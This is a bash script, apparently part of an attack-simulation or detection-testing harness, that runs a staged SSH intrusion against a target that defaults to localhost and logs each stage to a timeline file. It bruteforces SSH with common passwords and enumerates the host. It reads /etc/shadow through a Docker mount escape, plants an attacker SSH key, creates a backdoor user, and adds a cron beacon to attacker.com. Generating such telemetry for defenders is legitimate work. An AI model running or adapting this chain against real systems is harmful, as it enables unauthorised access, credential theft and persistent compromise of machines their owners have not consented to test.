#!/bin/bash
#
# Scenario 2: SSH Bruteforce & Lateral - Attack
# Executes SSH bruteforce and lateral movement
#

set -euo pipefail

TARGET="${TARGET:-localhost}"
TIMELINE_FILE="${SCENARIO_RUN_DIR}/attack_timeline.json"

# Initialize attack timeline
echo "[]" > "$TIMELINE_FILE"

log_attack() {
    local stage="$1"
    local description="$2"
    echo "[ATTACK] $description"

    python3 -c "
import json
timeline = json.load(open('$TIMELINE_FILE'))
timeline.append({
    'timestamp': '$(date -u +"%Y-%m-%dT%H:%M:%SZ")',
    'epoch': $(date +%s),
    'stage': '$stage',
    'description': '$description'
})
json.dump(timeline, open('$TIMELINE_FILE', 'w'), indent=2)
" 2>/dev/null || true
}

log_attack "start" "Beginning SSH bruteforce attack"

# Stage 1: Reconnaissance
log_attack "reconnaissance" "SSH service discovery"
nmap -p 22 $TARGET >/dev/null 2>&1 || true
sleep 2

# Stage 2: SSH Bruteforce
log_attack "initial_access" "SSH bruteforce attack"

# Create password list
cat > /tmp/passwords.txt <<'EOF'
admin
root
123456
password
qwerty
test
user
admin123
password123
EOF

# Simulate bruteforce with wrong passwords
log_attack "initial_access" "Attempting SSH login with common passwords"
for pass in admin root 123456 password qwerty; do
    sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 testuser@$TARGET "echo test" 2>/dev/null || true
    sleep 1
done

sleep 2

# Stage 3: Successful Login
log_attack "execution" "Successful SSH login with weak password"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "whoami" >/dev/null 2>&1 || true
sleep 2

# Stage 4: Enumeration
log_attack "execution" "System enumeration after successful login"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "id" >/dev/null 2>&1 || true
sleep 1

sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "groups" >/dev/null 2>&1 || true
sleep 1

sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "uname -a" >/dev/null 2>&1 || true
sleep 2

# Stage 5: Discover Docker access
log_attack "lateral_movement" "Discovering Docker socket access"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "docker ps" >/dev/null 2>&1 || true
sleep 2

sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET "docker images" >/dev/null 2>&1 || true
sleep 2

# Stage 6: Attempt privilege escalation via Docker
log_attack "lateral_movement" "Attempting privilege escalation via Docker"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET \
    "docker run --rm -v /:/host alpine cat /host/etc/shadow" >/dev/null 2>&1 || true
sleep 2

# Stage 7: Persistence via SSH key
log_attack "persistence" "Injecting SSH public key for persistence"

# Generate SSH key
ssh-keygen -t rsa -N "" -f /tmp/attacker_key -q 2>/dev/null || true

# Try to inject key
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET \
    "mkdir -p ~/.ssh && chmod 700 ~/.ssh" >/dev/null 2>&1 || true
sleep 1

sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET \
    "echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC... attacker@evil' >> ~/.ssh/authorized_keys" >/dev/null 2>&1 || true
sleep 2

# Stage 8: Create backdoor user (will likely fail without sudo)
log_attack "persistence" "Attempting to create backdoor user"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET \
    "useradd -m backdoor 2>/dev/null || true" >/dev/null 2>&1 || true
sleep 1

# Stage 9: Attempt cron persistence
log_attack "persistence" "Attempting cron-based persistence"
sshpass -p "password123" ssh -o StrictHostKeyChecking=no testuser@$TARGET \
    "echo '*/5 * * * * curl http://attacker.com/beacon' | crontab -" >/dev/null 2>&1 || true
sleep 2

log_attack "complete" "Attack sequence complete"

echo "[ATTACK] SSH attack stages executed"
echo "[ATTACK] Timeline saved to: $TIMELINE_FILE"

# Cleanup
rm -f /tmp/passwords.txt /tmp/attacker_key /tmp/attacker_key.pub 2>/dev/null || true

exit 0
